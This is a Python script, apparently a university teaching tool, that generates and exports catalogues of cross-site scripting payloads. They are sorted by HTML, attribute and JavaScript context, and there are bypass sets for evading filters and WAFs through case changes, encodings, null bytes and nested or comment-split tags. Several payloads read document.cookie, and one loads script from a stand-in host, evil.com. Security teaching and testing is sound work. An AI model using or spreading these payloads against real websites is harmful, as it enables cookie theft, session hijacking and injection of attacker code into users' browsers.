#!/usr/bin/env python3
"""
XSS Payload Generator Module
Educational Framework for Air University
Purpose: Generate XSS payload templates for educational and authorized testing only

⚠️ EDUCATIONAL USE ONLY - AUTHORIZED TESTING REQUIRED
"""

import argparse
import json
import base64
import urllib.parse
import os
from datetime import datetime
from typing import List, Dict

try:
    from colorama import Fore, Style, init
    init(autoreset=True)
    HAS_COLOR = True
except ImportError:
    # Fallback if colorama not installed
    HAS_COLOR = False
    class Fore:
        GREEN = RED = YELLOW = CYAN = ''
    class Style:
        RESET_ALL = ''


class XSSPayloadGenerator:
    """
    Educational XSS Payload Template Generator
    Demonstrates exploitation patterns and bypass techniques
    """
    
    def __init__(self):
        self.version = "1.0.0"
        self.author = "Air University - XSS Module"
        
    def generate_html_context_payloads(self) -> List[str]:
        """
        Generate XSS payloads for HTML context
        These demonstrate how attackers inject scripts in HTML body
        """
        payloads = [
            # Basic payloads
            "<script>alert('XSS')</script>",
            "<script>alert(document.cookie)</script>",
            "<script>alert(document.domain)</script>",
            "<script>alert(window.origin)</script>",
            
            # Image-based XSS
            "<img src=x onerror=alert('XSS')>",
            "<img src=x onerror=alert(document.cookie)>",
            "<img src=javascript:alert('XSS')>",
            
            # SVG-based XSS
            "<svg/onload=alert('XSS')>",
            "<svg><script>alert('XSS')</script></svg>",
            "<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>",
            
            # Body tag XSS
            "<body onload=alert('XSS')>",
            "<body onpageshow=alert('XSS')>",
            
            # Iframe XSS
            "<iframe src=javascript:alert('XSS')>",
            "<iframe onload=alert('XSS')>",
            
            # Input field XSS
            "<input onfocus=alert('XSS') autofocus>",
            "<input onblur=alert('XSS') autofocus>",
            
            # Details/Summary XSS
            "<details open ontoggle=alert('XSS')>",
            "<details><summary>Click</summary><script>alert('XSS')</script></details>",
            
            # Video/Audio XSS
            "<video src=x onerror=alert('XSS')>",
            "<audio src=x onerror=alert('XSS')>",
        ]
        return payloads
    
    def generate_attribute_context_payloads(self) -> List[str]:
        """
        Generate XSS payloads for HTML attribute context
        Breaking out of attributes to execute code
        """
        payloads = [
            # Breaking out of double quotes
            "\" onmouseover=\"alert('XSS')\"",
            "\" onfocus=\"alert('XSS')\" autofocus=\"",
            "\" onclick=\"alert('XSS')\"",
            "\" onerror=\"alert('XSS')\"",
            
            # Breaking out of single quotes
            "' onmouseover='alert(\"XSS\")'",
            "' onfocus='alert(\"XSS\")' autofocus='",
            "' onclick='alert(\"XSS\")'",
            "' onerror='alert(\"XSS\")'",
            
            # Without quotes (space-based)
            " onmouseover=alert('XSS') ",
            " onfocus=alert('XSS') autofocus ",
            " onclick=alert(1) x=",
            
            # Complete tag injection
            "\"><script>alert('XSS')</script>",
            "'><script>alert('XSS')</script>",
            "\"><img src=x onerror=alert('XSS')>",
            
            # Event handlers in different contexts
            "\" style=\"animation-name:xss\" onanimationstart=\"alert('XSS')\"",
        ]
        return payloads
    
    def generate_javascript_context_payloads(self) -> List[str]:
        """
        Generate XSS payloads for JavaScript context
        Breaking out of JS strings and executing code
        """
        payloads = [
            # Breaking out of script tags
            "</script><script>alert('XSS')</script>",
            "</script><img src=x onerror=alert('XSS')>",
            "</script><svg/onload=alert('XSS')>",
            
            # Breaking out of strings
            "'; alert('XSS'); //",
            "\"; alert('XSS'); //",
            "'; alert(document.cookie); //",
            "\"; alert(document.cookie); //",
            
            # Template literals (ES6)
            "${alert('XSS')}",
            "${alert(document.cookie)}",
            "`; alert('XSS'); //",
            
            # Comment-based bypass
            "//'; alert('XSS'); //",
            "/*'; alert('XSS'); //*/",
            "<!--'; alert('XSS'); //-->",
            
            # Multiple statement injection
            "';var a=1;alert('XSS');//",
            "\";var a=1;alert('XSS');//",
            
            # Expression injection
            "1;alert('XSS')",
            "1);alert('XSS');//",
        ]
        return payloads
    
    def generate_bypass_payloads(self) -> Dict[str, List[str]]:
        """
        Generate bypass payloads demonstrating evasion techniques
        Shows how attackers try to evade filters and WAFs
        """
        bypasses = {
            'case_manipulation': [
                "<ScRiPt>alert('XSS')</ScRiPt>",
                "<sCrIpT>alert('XSS')</sCrIpT>",
                "<IMG SRC=x ONERROR=alert('XSS')>",
                "<SvG/OnLoAd=alert('XSS')>",
                "<BODY ONLOAD=alert('XSS')>",
            ],
            
            'encoding': [
                # HTML entity encoding
                "&#60;script&#62;alert('XSS')&#60;/script&#62;",
                "&#x3C;script&#x3E;alert('XSS')&#x3C;/script&#x3E;",
                
                # URL encoding
                "%3Cscript%3Ealert('XSS')%3C/script%3E",
                "%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E",
                
                # Unicode encoding
                "\\u003cscript\\u003ealert('XSS')\\u003c/script\\u003e",
                
                # Hex encoding
                "\\x3cscript\\x3ealert('XSS')\\x3c/script\\x3e",
            ],
            
            'tag_switching': [
                # Alternative event handlers
                "<marquee onstart=alert('XSS')>",
                "<select onfocus=alert('XSS') autofocus>",
                "<textarea onfocus=alert('XSS') autofocus>",
                "<keygen onfocus=alert('XSS') autofocus>",
                
                # Less common tags
                "<object data=javascript:alert('XSS')>",
                "<embed src=javascript:alert('XSS')>",
                
                # Obfuscated tags
                "<<script>alert('XSS')//<</script>",
                "<script>alert('XSS')<!--",
            ],
            
            'whitespace_abuse': [
                "<img/src=x/onerror=alert('XSS')>",
                "<img\tsrc=x\tonerror=alert('XSS')>",
                "<img\nsrc=x\nonerror=alert('XSS')>",
                "<img\rsrc=x\ronerror=alert('XSS')>",
                "<svg/onload=alert('XSS')>",
                "<svg\nonload=alert('XSS')>",
            ],
            
            'null_byte': [
                "<script>alert('XSS')%00</script>",
                "<img src=x%00onerror=alert('XSS')>",
                "<svg/onload=alert('XSS')%00>",
            ],
            
            'filter_evasion': [
                # Comment insertion
                "<scr<!--comment-->ipt>alert('XSS')</scr<!--comment-->ipt>",
                "<img sr<!--comment-->c=x one<!--comment-->rror=alert('XSS')>",
                
                # Multiple encoding
                "&#x3C;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;alert('XSS')",
                
                # Mixed case with encoding
                "<ScR%69pT>alert('XSS')</sCr%69pT>",
                
                # Nested tags
                "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
                
                # Alternative syntax
                "<script/src=//evil.com/xss.js>",
            ],
            
            'context_breaking': [
                # Break out and inject
                "\"><script>alert('XSS')</script><\"",
                "'><script>alert('XSS')</script><'",
                
                # Close and reopen
                "</title><script>alert('XSS')</script>",
                "</textarea><script>alert('XSS')</script>",
                "</style><script>alert('XSS')</script>",
            ]
        }
        return bypasses
    
    def encode_payload(self, payload: str, encoding_type: str) -> str:
        """
        Apply encoding to payloads for demonstration
        
        Args:
            payload: The payload string to encode
            encoding_type: Type of encoding (url, base64, hex, html)
        
        Returns:
            Encoded payload string
        """
        if encoding_type == 'url':
            return urllib.parse.quote(payload)
        elif encoding_type == 'base64':
            return base64.b64encode(payload.encode()).decode()
        elif encoding_type == 'hex':
            return ''.join([f'\\x{ord(c):02x}' for c in payload])
        elif encoding_type == 'html':
            return ''.join([f'&#x{ord(c):02x};' for c in payload])
        else:
            return payload
    
    def generate_all_payloads(self) -> Dict:
        """
        Generate all payload types and return structured data
        
        Returns:
            Dictionary containing all payloads organized by type and context
        """
        all_payloads = {
            'xss_type': {
                'reflected': {
                    'description': 'Reflected XSS - Payload in URL/request, immediately reflected in response',
                    'contexts': {
                        'html': self.generate_html_context_payloads(),
                        'attribute': self.generate_attribute_context_payloads(),
                        'javascript': self.generate_javascript_context_payloads()
                    }
                },
                'stored': {
                    'description': 'Stored XSS - Payload saved in database, executed when page loads',
                    'contexts': {
                        'html': self.generate_html_context_payloads(),
                        'attribute': self.generate_attribute_context_payloads(),
                        'javascript': self.generate_javascript_context_payloads()
                    }
                },
                'dom_based': {
                    'description': 'DOM-based XSS - Client-side JavaScript processes user input unsafely',
                    'contexts': {
                        'javascript': self.generate_javascript_context_payloads(),
                        'html': self.generate_html_context_payloads()
                    }
                }
            },
            'bypass_techniques': self.generate_bypass_payloads(),
            'metadata': {
                'generated_at': datetime.now().isoformat(),
                'version': self.version,
                'author': self.author,
                'module': 'XSS',
                'total_payloads': 0
            }
        }
        
        # Calculate total payloads
        total = 0
        for xss_type in all_payloads['xss_type'].values():
            for context_payloads in xss_type.get('contexts', {}).values():
                total += len(context_payloads)
        for bypass_list in all_payloads['bypass_techniques'].values():
            total += len(bypass_list)
        
        all_payloads['metadata']['total_payloads'] = total
        
        return all_payloads
    
    def export_to_json(self, payloads: Dict, filename: str):
        """Export payloads to JSON file"""
        # Create directory if it doesn't exist
        os.makedirs(os.path.dirname(filename) if os.path.dirname(filename) else '.', exist_ok=True)
        
        with open(filename, 'w') as f:
            json.dump(payloads, f, indent=2)
        print(f"{Fore.GREEN}[+] Payloads exported to: {filename}")
    
    def export_to_txt(self, payloads: Dict, filename: str):
        """Export payloads to TXT catalog format"""
        # Create directory if it doesn't exist
        os.makedirs(os.path.dirname(filename) if os.path.dirname(filename) else '.', exist_ok=True)
        
        with open(filename, 'w') as f:
            f.write("=" * 80 + "\n")
            f.write("XSS PAYLOAD TEMPLATES - EDUCATIONAL USE ONLY\n")
            f.write("Air University - XSS Module\n")
            f.write("=" * 80 + "\n\n")
            f.write("⚠️  WARNING: These are educational templates only!\n")
            f.write("⚠️  Only use on systems you own or have written authorization to test.\n")
            f.write("⚠️  Unauthorized use is ILLEGAL.\n\n")
            f.write("=" * 80 + "\n\n")
            
            # XSS Types
            for xss_type, data in payloads['xss_type'].items():
                f.write(f"\n{'=' * 80}\n")
                f.write(f"{xss_type.upper().replace('_', ' ')} XSS\n")
                f.write(f"Description: {data['description']}\n")
                f.write(f"{'=' * 80}\n\n")
                
                for context, context_payloads in data.get('contexts', {}).items():
                    f.write(f"\n--- {context.upper()} CONTEXT ---\n")
                    f.write(f"Total Payloads: {len(context_payloads)}\n\n")
                    for i, payload in enumerate(context_payloads, 1):
                        f.write(f"{i:3d}. {payload}\n")
                    f.write("\n")
            
            # Bypass Techniques
            f.write(f"\n\n{'=' * 80}\n")
            f.write("BYPASS TECHNIQUES\n")
            f.write("These demonstrate how attackers evade filters and WAFs\n")
            f.write(f"{'=' * 80}\n\n")
            
            for technique, technique_payloads in payloads['bypass_techniques'].items():
                f.write(f"\n--- {technique.upper().replace('_', ' ')} ---\n")
                f.write(f"Total Payloads: {len(technique_payloads)}\n\n")
                for i, payload in enumerate(technique_payloads, 1):
                    f.write(f"{i:3d}. {payload}\n")
                f.write("\n")
            
            # Metadata
            f.write(f"\n{'=' * 80}\n")
            f.write("METADATA\n")
            f.write(f"{'=' * 80}\n")
            f.write(f"Generated: {payloads['metadata']['generated_at']}\n")
            f.write(f"Version: {payloads['metadata']['version']}\n")
            f.write(f"Total Payloads: {payloads['metadata']['total_payloads']}\n")
            f.write("\n" + "=" * 80 + "\n")
        
        print(f"{Fore.GREEN}[+] Payloads exported to: {filename}")
    
    def display_payloads(self, payloads: Dict, context: str = None):
        """Display payloads in CLI with formatting"""
        print(f"\n{Fore.CYAN}{'=' * 80}")
        print(f"{Fore.YELLOW}XSS PAYLOAD GENERATOR v{self.version}")
        print(f"{Fore.GREEN}{self.author}")
        print(f"{Fore.CYAN}{'=' * 80}\n")
        
        if context and context != 'all':
            # Display specific context
            print(f"{Fore.YELLOW}Showing payloads for: {context.upper()} context\n")
            for xss_type, data in payloads['xss_type'].items():
                if context in data.get('contexts', {}):
                    print(f"\n{Fore.GREEN}[{xss_type.upper()}] {context.upper()} Context:")
                    print(f"{Fore.CYAN}{data['description']}")
                    print(f"Total: {len(data['contexts'][context])} payloads\n")
                    for i, payload in enumerate(data['contexts'][context][:5], 1):  # Show first 5
                        print(f"  {i}. {payload}")
                    if len(data['contexts'][context]) > 5:
                        print(f"  ... and {len(data['contexts'][context]) - 5} more")
        else:
            # Display summary
            for xss_type, data in payloads['xss_type'].items():
                print(f"\n{Fore.YELLOW}{'─' * 80}")
                print(f"{Fore.YELLOW}{xss_type.upper().replace('_', ' ')} XSS")
                print(f"{Fore.CYAN}{data['description']}\n")
                
                for ctx, ctx_payloads in data.get('contexts', {}).items():
                    print(f"{Fore.GREEN}  [{ctx.upper()} Context] - {len(ctx_payloads)} payloads")
        
        print(f"\n{Fore.YELLOW}{'─' * 80}")
        print(f"{Fore.YELLOW}BYPASS TECHNIQUES")
        for technique, technique_payloads in payloads['bypass_techniques'].items():
            print(f"{Fore.GREEN}  [{technique.upper().replace('_', ' ')}] - {len(technique_payloads)} payloads")
        
        print(f"\n{Fore.CYAN}{'=' * 80}")
        print(f"{Fore.GREEN}Total Payloads Generated: {payloads['metadata']['total_payloads']}")
        print(f"{Fore.CYAN}{'=' * 80}\n")


def main():
    """Main CLI function"""
    parser = argparse.ArgumentParser(
        description='XSS Payload Generator - Educational Framework for Air University',
        epilog='⚠️  FOR AUTHORIZED TESTING AND EDUCATIONAL PURPOSES ONLY',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    
    parser.add_argument('--module', default='xss', help='Module name (default: xss)')
    parser.add_argument('--context', 
                       choices=['html', 'attribute', 'javascript', 'all'],
                       default='all', 
                       help='XSS context type (default: all)')
    parser.add_argument('--encode', 
                       choices=['url', 'base64', 'hex', 'html', 'none'],
                       default='none', 
                       help='Encoding type for payloads')
    parser.add_argument('--export-json', 
                       metavar='FILE',
                       help='Export payloads to JSON file')
    parser.add_argument('--export-txt', 
                       metavar='FILE',
                       help='Export payloads to TXT catalog')
    parser.add_argument('--show-bypass', 
                       action='store_true', 
                       help='Display bypass technique examples')
    parser.add_argument('--list-contexts',
                       action='store_true',
                       help='List all available contexts')
    parser.add_argument('--version', 
                       action='version', 
                       version='%(prog)s 1.0.0')
    
    args = parser.parse_args()
    
    # Display banner
    print(f"\n{Fore.CYAN}{'=' * 80}")
    print(f"{Fore.YELLOW}   XSS PAYLOAD GENERATOR MODULE")
    print(f"{Fore.GREEN}   Air University - Educational Framework")
    print(f"{Fore.RED}   ⚠️  AUTHORIZED USE ONLY - NOT FOR MALICIOUS PURPOSES")
    print(f"{Fore.CYAN}{'=' * 80}\n")
    
    # Initialize generator
    generator = XSSPayloadGenerator()
    
    # List contexts if requested
    if args.list_contexts:
        print(f"{Fore.YELLOW}Available Contexts:")
        print(f"{Fore.GREEN}  - html       : HTML body context")
        print(f"{Fore.GREEN}  - attribute  : HTML attribute context")
        print(f"{Fore.GREEN}  - javascript : JavaScript context")
        print(f"{Fore.GREEN}  - all        : All contexts")
        return
    
    # Generate payloads
    print(f"{Fore.YELLOW}[*] Generating XSS payload templates...")
    all_payloads = generator.generate_all_payloads()
    
    print(f"{Fore.GREEN}[+] Generated {all_payloads['metadata']['total_payloads']} payload templates\n")
    
    # Apply encoding if specified
    if args.encode != 'none':
        print(f"{Fore.YELLOW}[*] Applying {args.encode} encoding...\n")
    
    # Display payloads
    generator.display_payloads(all_payloads, args.context)
    
    # Show bypass techniques if requested
    if args.show_bypass:
        print(f"\n{Fore.YELLOW}{'=' * 80}")
        print(f"{Fore.YELLOW}BYPASS TECHNIQUE EXAMPLES:")
        print(f"{Fore.YELLOW}{'=' * 80}\n")
        for technique, payloads in all_payloads['bypass_techniques'].items():
            print(f"\n{Fore.GREEN}{technique.upper().replace('_', ' ')}:")
            for i, payload in enumerate(payloads[:3], 1):  # Show first 3
                if args.encode != 'none':
                    payload = generator.encode_payload(payload, args.encode)
                print(f"  {i}. {payload}")
            if len(payloads) > 3:
                print(f"  ... and {len(payloads) - 3} more")
    
    # Export to JSON
    if args.export_json:
        print(f"\n{Fore.YELLOW}[*] Exporting to JSON...")
        generator.export_to_json(all_payloads, args.export_json)
    
    # Export to TXT
    if args.export_txt:
        print(f"\n{Fore.YELLOW}[*] Exporting to TXT catalog...")
        generator.export_to_txt(all_payloads, args.export_txt)
    
    # Educational disclaimer
    print(f"\n{Fore.RED}{'=' * 80}")
    print(f"{Fore.RED}⚠️  EDUCATIONAL DISCLAIMER:")
    print(f"{Fore.YELLOW}These payloads are TEMPLATES for learning and authorized testing only.")
    print(f"{Fore.YELLOW}Unauthorized use against systems you don't own is ILLEGAL and UNETHICAL.")
    print(f"{Fore.YELLOW}Always obtain written permission before security testing.")
    print(f"{Fore.YELLOW}This tool is for DEFENSIVE research and understanding vulnerabilities.")
    print(f"{Fore.RED}{'=' * 80}\n")


if __name__ == "__main__":
    main()
